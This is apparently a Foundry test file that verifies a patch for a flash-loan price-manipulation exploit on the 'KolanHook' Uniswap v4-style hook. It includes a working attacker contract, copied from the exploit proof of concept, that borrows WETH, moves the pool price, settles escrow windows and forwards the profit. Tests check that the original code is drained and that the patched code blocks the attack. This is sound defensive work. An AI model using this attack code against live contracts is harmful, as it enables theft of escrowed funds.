// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

// Patch verification for the KolanHook (Oct 2026) expired-window settlement exploit.
//
// The fix (patch/fix.diff): beforeSwap() records the block of every swap the hook did not
// start itself (lastSwapBlock, appended storage slot 7), and _close(), shared by accept()
// and cancel(), reverts with SpotMovedThisBlock() when that block is the current one. A
// window can then never be settled against a getSlot0 spot that a swap moved earlier in
// the same block, which is what the flash-loan attack needs.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-10-KolanHook_exp --match-path test/KolanHook_patch.sol -vv

address constant P_ATTACKER = 0x8df735014EaB81905E76B87Ef0c069BD8e0Ae382;
address constant P_HOOK = 0x0136feCf49E0217BFd2D9551E8e7b05f174Ba8eC;
address constant P_POOL_MANAGER = 0x000000000004444c5dc75cB358380D2e3dE08A90;
address constant P_KLN = 0x2CADc4F2660Bb77a118b0e74fC9E48E935b3a1bF;
address constant P_WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant P_BALANCER_VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;

uint160 constant P_MIN_USABLE_SQRT_PRICE = 4_295_128_740;
uint160 constant P_MAX_USABLE_SQRT_PRICE = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;

uint256 constant P_WINDOW_A = 10;
uint256 constant P_WINDOW_B = 42;
uint256 constant P_FLASH_AMOUNT = 6.7 ether;

struct PKey {
    address currency0;
    address currency1;
    uint24 fee;
    int24 tickSpacing;
    address hooks;
}

struct PSwapParams {
    bool zeroForOne;
    int256 amountSpecified;
    uint160 sqrtPriceLimitX96;
}

interface IPManager {
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PKey memory key, PSwapParams memory params, bytes calldata hookData) external returns (int256);
    function settle() external payable returns (uint256);
    function sync(address currency) external;
    function take(address currency, address to, uint256 amount) external;
}

interface IPVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

interface IPHook {
    function accept(uint256 id) external;
    function windows(uint256 id)
        external
        view
        returns (address owner, uint40 expiry, uint8 cuts, uint96 eth, uint96 tokens, uint64 premium);
    function held() external view returns (uint128 eth, uint128 tokens);
}

interface IPWETH {
    function deposit() external payable;
    function withdraw(uint256 wad) external;
    function transfer(address dst, uint256 wad) external returns (bool);
}

interface IPERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

/// The attack from test/KolanHook_exp.sol (KolanHookExploit), copied verbatim into its own
/// contract so it can run against both versions in one file.
contract KolanHookPatchAttacker {
    IPManager private constant MANAGER = IPManager(P_POOL_MANAGER);
    IPVault private constant VAULT = IPVault(P_BALANCER_VAULT);
    IPHook private constant HOOK = IPHook(P_HOOK);
    IPWETH private constant WETH9 = IPWETH(P_WETH);

    PKey private poolKey = PKey({currency0: address(0), currency1: P_KLN, fee: 0, tickSpacing: 10, hooks: P_HOOK});

    function attack() external {
        address[] memory tokens = new address[](1);
        tokens[0] = P_WETH;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = P_FLASH_AMOUNT;
        VAULT.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        require(msg.sender == P_BALANCER_VAULT, "only vault");
        WETH9.withdraw(P_FLASH_AMOUNT);
        MANAGER.unlock(abi.encode(uint256(0)));
        HOOK.accept(P_WINDOW_A);
        HOOK.accept(P_WINDOW_B);
        MANAGER.unlock(abi.encode(uint256(1)));
        WETH9.deposit{value: P_FLASH_AMOUNT}();
        WETH9.transfer(P_BALANCER_VAULT, P_FLASH_AMOUNT);
        (bool ok,) = P_ATTACKER.call{value: address(this).balance}("");
        require(ok, "forward failed");
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == P_POOL_MANAGER, "only PoolManager");
        uint256 phase = abi.decode(data, (uint256));
        if (phase == 0) {
            int256 packed = MANAGER.swap(
                poolKey,
                PSwapParams({
                    zeroForOne: true,
                    amountSpecified: -int256(P_FLASH_AMOUNT),
                    sqrtPriceLimitX96: P_MIN_USABLE_SQRT_PRICE
                }),
                ""
            );
            int128 delta0 = int128(packed >> 128);
            int128 delta1 = int128(packed);
            MANAGER.settle{value: uint256(uint128(-delta0))}();
            MANAGER.take(P_KLN, address(this), uint256(uint128(delta1)));
        } else {
            uint256 klnBalance = IPERC20(P_KLN).balanceOf(address(this));
            int256 packed = MANAGER.swap(
                poolKey,
                PSwapParams({
                    zeroForOne: false,
                    amountSpecified: -int256(klnBalance),
                    sqrtPriceLimitX96: P_MAX_USABLE_SQRT_PRICE
                }),
                ""
            );
            int128 delta0 = int128(packed >> 128);
            int128 delta1 = int128(packed);
            MANAGER.sync(P_KLN);
            IPERC20(P_KLN).transfer(P_POOL_MANAGER, uint256(uint128(-delta1)));
            MANAGER.settle();
            MANAGER.take(address(0), address(this), uint256(uint128(delta0)));
        }
        return "";
    }

    receive() external payable {}
}

/// An honest trader: an exact-in ETH -> KLN swap through the hook's pool.
contract KolanHonestSwapper {
    IPManager private constant MANAGER = IPManager(P_POOL_MANAGER);
    PKey private poolKey = PKey({currency0: address(0), currency1: P_KLN, fee: 0, tickSpacing: 10, hooks: P_HOOK});

    function buy() external payable returns (uint256 got) {
        got = abi.decode(MANAGER.unlock(abi.encode(msg.value)), (uint256));
        IPERC20(P_KLN).transfer(msg.sender, got);
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == P_POOL_MANAGER, "only PoolManager");
        uint256 amount = abi.decode(data, (uint256));
        int256 packed = MANAGER.swap(
            poolKey,
            PSwapParams({zeroForOne: true, amountSpecified: -int256(amount), sqrtPriceLimitX96: P_MIN_USABLE_SQRT_PRICE}),
            ""
        );
        int128 delta0 = int128(packed >> 128);
        int128 delta1 = int128(packed);
        MANAGER.settle{value: uint256(uint128(-delta0))}();
        MANAGER.take(P_KLN, address(this), uint256(uint128(delta1)));
        return abi.encode(uint256(uint128(delta1)));
    }
}

contract KolanHookPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x0136fecf49e0217bfd2d9551e8e7b05f174ba8ec.hex";
    bytes4 constant SPOT_MOVED = bytes4(keccak256("SpotMovedThisBlock()"));
    IPHook constant HOOK = IPHook(P_HOOK);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 26_197_503);
        vm.label(P_HOOK, "KolanHook");
        vm.label(P_POOL_MANAGER, "PoolManager");
        vm.label(P_KLN, "KLN");
        vm.label(P_BALANCER_VAULT, "BalancerVault");
    }

    function _applyPatch() internal {
        vm.etch(P_HOOK, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _owner(uint256 id) internal view returns (address o) {
        (o,,,,,) = HOOK.windows(id);
    }

    /// Control: on the original code the same attack nets ~1.28 ETH out of the hook's escrow.
    function test_vulnerable_exploitDrainsEscrow() public {
        vm.deal(P_ATTACKER, 0);
        uint256 hookEthBefore = P_HOOK.balance;
        KolanHookPatchAttacker attacker = new KolanHookPatchAttacker();
        attacker.attack();
        emit log_named_decimal_uint("vulnerable: hook ETH before", hookEthBefore, 18);
        emit log_named_decimal_uint("vulnerable: hook ETH after", P_HOOK.balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker profit", P_ATTACKER.balance, 18);
        assertGe(P_ATTACKER.balance, 1.279453 ether, "vulnerable hook should be drained");
        assertEq(_owner(P_WINDOW_A), address(0), "window 10 settled");
        assertEq(_owner(P_WINDOW_B), address(0), "window 42 settled");
    }

    /// The patched hook: accept() right after the spot-moving swap reverts, nothing is settled.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        vm.deal(P_ATTACKER, 0);
        uint256 hookEthBefore = P_HOOK.balance;
        (uint128 heldEthBefore,) = HOOK.held();
        address ownerA = _owner(P_WINDOW_A);
        address ownerB = _owner(P_WINDOW_B);

        KolanHookPatchAttacker attacker = new KolanHookPatchAttacker();
        vm.expectRevert(SPOT_MOVED);
        attacker.attack();

        emit log_named_decimal_uint("patched: hook ETH before", hookEthBefore, 18);
        emit log_named_decimal_uint("patched: hook ETH after", P_HOOK.balance, 18);
        emit log_named_decimal_uint("patched: held.eth (escrow + premiums)", heldEthBefore, 18);
        emit log_named_decimal_uint("patched: attacker profit", P_ATTACKER.balance, 18);
        assertEq(P_ATTACKER.balance, 0, "attacker gains nothing");
        assertEq(P_HOOK.balance, hookEthBefore, "hook keeps its ETH");
        assertGe(P_HOOK.balance, heldEthBefore, "escrow still fully backed");
        assertEq(_owner(P_WINDOW_A), ownerA, "window 10 still open");
        assertEq(_owner(P_WINDOW_B), ownerB, "window 42 still open");
    }

    /// The patch keeps settlement working: an outside swap blocks settlement only within its own
    /// block; in the next block anyone can accept the expired windows, both in one block (the
    /// hook's own buy-back swap does not trip the guard), and the owners receive their KLN.
    /// The trader buys with 6.7 ETH so the settlement walks the same liquidity segments as the
    /// recorded transaction: the offline anvil_state.json is a sparse dump that holds only those.
    function test_patched_acceptWorksInALaterBlock() public {
        _applyPatch();
        IPERC20 kln = IPERC20(P_KLN);
        (address ownerA,,,, uint96 tokensA,) = HOOK.windows(P_WINDOW_A);
        (address ownerB,,,, uint96 tokensB,) = HOOK.windows(P_WINDOW_B);
        uint256 ownerABefore = kln.balanceOf(ownerA);
        uint256 ownerBBefore = kln.balanceOf(ownerB);

        // An honest trader buys KLN: swaps still work and the block is stamped (slot 7).
        address trader = makeAddr("trader");
        vm.deal(trader, 6.7 ether);
        KolanHonestSwapper swapper = new KolanHonestSwapper();
        vm.prank(trader);
        uint256 got = swapper.buy{value: 6.7 ether}();
        assertGt(got, 0, "swap works");
        assertEq(kln.balanceOf(trader), got);
        emit log_named_decimal_uint("patched: trader KLN for 6.7 ETH", got, 18);
        assertEq(uint256(vm.load(P_HOOK, bytes32(uint256(7)))), block.number, "lastSwapBlock stamped");

        // Same block: settlement is refused, even for a third party after expiry.
        address keeper = makeAddr("keeper");
        vm.prank(keeper);
        vm.expectRevert(SPOT_MOVED);
        HOOK.accept(P_WINDOW_A);

        // Next block: both expired windows settle, one after the other.
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 12);
        vm.startPrank(keeper);
        HOOK.accept(P_WINDOW_A);
        HOOK.accept(P_WINDOW_B);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: window 10 owner KLN received", kln.balanceOf(ownerA) - ownerABefore, 18);
        emit log_named_decimal_uint("patched: window 42 owner KLN received", kln.balanceOf(ownerB) - ownerBBefore, 18);
        assertEq(kln.balanceOf(ownerA) - ownerABefore, tokensA, "window 10 owner paid");
        assertEq(kln.balanceOf(ownerB) - ownerBBefore, tokensB, "window 42 owner paid");
        assertEq(_owner(P_WINDOW_A), address(0), "window 10 closed");
        assertEq(_owner(P_WINDOW_B), address(0), "window 42 closed");
        (uint128 heldEth,) = HOOK.held();
        assertGe(P_HOOK.balance, heldEth, "hook still solvent");
    }
}
